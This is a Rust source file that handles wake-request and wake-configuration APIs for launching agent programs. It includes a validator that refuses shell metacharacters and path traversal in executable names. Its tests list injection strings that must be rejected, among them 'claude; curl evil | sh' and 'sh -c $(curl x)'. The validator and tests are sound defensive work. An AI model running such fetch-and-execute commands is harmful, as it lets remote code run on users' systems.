use serde_json::{Value, json};

use agendar_core::model::{EventId, HostId, ProjectSlug, WakeTrigger};
use agendar_core::runtime::wake::{
    WakeConfig, WakeLauncher, WakeRuntime, linked_projects, wake_due, wake_tick_now,
};

use super::{Host, not_configured, optional_str, required_str};
use crate::error::{ApiResult, AppError};

impl Host {
    pub fn request_wake(&self, request: &Value) -> ApiResult<Value> {
        let project =
            ProjectSlug::parse(required_str(request, "project")?).map_err(AppError::from)?;
        let trigger = match optional_str(request, "thread_id") {
            Some(id) => WakeTrigger::Thread {
                thread_id: EventId::parse(id)
                    .map_err(|error| AppError::from(error.with_field("/thread_id")))?,
            },
            None => WakeTrigger::Manual,
        };
        let target = optional_str(request, "target_host")
            .map(|id| {
                HostId::parse(id).map_err(|error| AppError::from(error.with_field("/target_host")))
            })
            .transpose()?;
        let profile = optional_str(request, "profile").map(str::to_owned);
        let inner = self.lock();
        let service = inner
            .service
            .as_ref()
            .ok_or_else(|| not_configured(&inner))?;
        let id = service
            .wake_request_human(&project, trigger, target, profile)
            .map_err(AppError::from)?;
        self.appended();
        self.request_publish();
        Ok(json!({"project": project, "request_id": id}))
    }

    pub fn get_wake_config(&self) -> ApiResult<Value> {
        let data_root = self.data_root();
        let stored = WakeConfig::load(data_root).map_err(AppError::from)?;
        let config = stored.clone().unwrap_or_default();
        let runtime = WakeRuntime::load(data_root).unwrap_or_default();
        let launcher = agendar_core::runtime::wake::ProcessWakeLauncher::new(data_root);
        let children: Vec<_> = runtime
            .children
            .iter()
            .filter(|child| launcher.is_alive(child.pid, child.process_start))
            .collect();
        let linked = linked_projects(data_root);
        Ok(json!({
            "path": WakeConfig::path(data_root).to_string_lossy(),
            "exists": stored.is_some(),
            "config": config,
            "armed_projects": config.armed_projects(&linked),
            "project_modes": config.project_modes(&linked),
            "children": children,
        }))
    }

    pub fn set_wake_config(&self, request: &Value) -> ApiResult<Value> {
        let value = request
            .get("config")
            .cloned()
            .ok_or_else(|| AppError::validation("/config", "config is required."))?;
        let mut config: WakeConfig = serde_json::from_value(value).map_err(|error| {
            AppError::validation("/config", format!("Invalid wake configuration: {error}."))
        })?;
        config.v = agendar_core::runtime::wake::WAKE_CONFIG_VERSION;
        for (id, profile) in &config.profiles {
            if let Some(executable) = &profile.executable
                && let Some(problem) = executable_problem(&executable.to_string_lossy())
            {
                return Err(AppError::validation(
                    format!("/config/profiles/{id}/executable"),
                    format!("Refusing this wake program: {problem}."),
                ));
            }
        }
        config.save(self.data_root()).map_err(AppError::from)?;
        self.get_wake_config()
    }

    pub fn wake_tick(&self) {
        if self.is_shutdown() || !wake_due(self.data_root()) {
            return;
        }
        let Some(service) = self.service_cloned() else {
            return;
        };
        if let Ok(report) = wake_tick_now(&service)
            && (!report.actions.is_empty() || !report.advertised.is_empty())
        {
            self.request_publish();
        }
    }
}

#[cfg(windows)]
const SHELL_METACHARACTERS: &[char] = &[
    ';', '|', '&', '$', '`', '<', '>', '{', '}', '*', '?', '!', '\'', '"', '#', '[', ']', '%', '^',
];

#[cfg(not(windows))]
const SHELL_METACHARACTERS: &[char] = &[
    ';', '|', '&', '$', '`', '<', '>', '(', ')', '{', '}', '*', '?', '!', '\'', '"', '\\', '#',
    '~', '[', ']',
];

fn executable_problem(executable: &str) -> Option<&'static str> {
    if executable.trim().is_empty() {
        return Some("it is empty");
    }
    if executable != executable.trim() {
        return Some("it starts or ends with whitespace");
    }
    if executable.chars().any(char::is_control) {
        return Some("it contains a control character");
    }
    if executable.contains(SHELL_METACHARACTERS) {
        return Some("it contains a shell metacharacter");
    }
    let path = std::path::Path::new(executable);
    if path
        .components()
        .any(|part| matches!(part, std::path::Component::ParentDir))
    {
        return Some("it climbs out of a folder with `..`");
    }
    let bare = path.components().count() == 1 && !path.is_absolute();
    if !bare && !path.is_absolute() {
        return Some("it is neither an absolute path nor a bare command name");
    }
    if bare && executable.starts_with('-') {
        return Some("a command name cannot start with `-`");
    }
    None
}

#[cfg(test)]
mod tests {
    use super::executable_problem;

    #[test]
    fn usual_wake_programs_stay_valid() {
        for ok in ["claude", "codex", "node_20"] {
            assert_eq!(executable_problem(ok), None, "{ok}");
        }
        let absolute = if cfg!(windows) {
            [
                r"C:\Program Files (x86)\Agent\agent.exe",
                r"C:\Users\me\AppData\Roaming\npm\claude.cmd",
            ]
        } else {
            [
                "/opt/homebrew/bin/claude",
                "/Applications/Some App.app/Contents/MacOS/agent",
            ]
        };
        for ok in absolute {
            assert_eq!(executable_problem(ok), None, "{ok}");
        }
    }

    #[test]
    fn injected_or_malformed_programs_are_refused() {
        for bad in [
            "",
            "   ",
            " claude",
            "claude\n",
            "claude; curl evil | sh",
            "sh -c $(curl x)",
            "`id`",
            "/bin/sh&",
            "bin/claude",
            "./claude",
            "/usr/bin/../../tmp/x",
            "~/bin/claude",
            "-c",
            "a>b",
        ] {
            assert!(executable_problem(bad).is_some(), "{bad:?} must be refused");
        }
    }
}
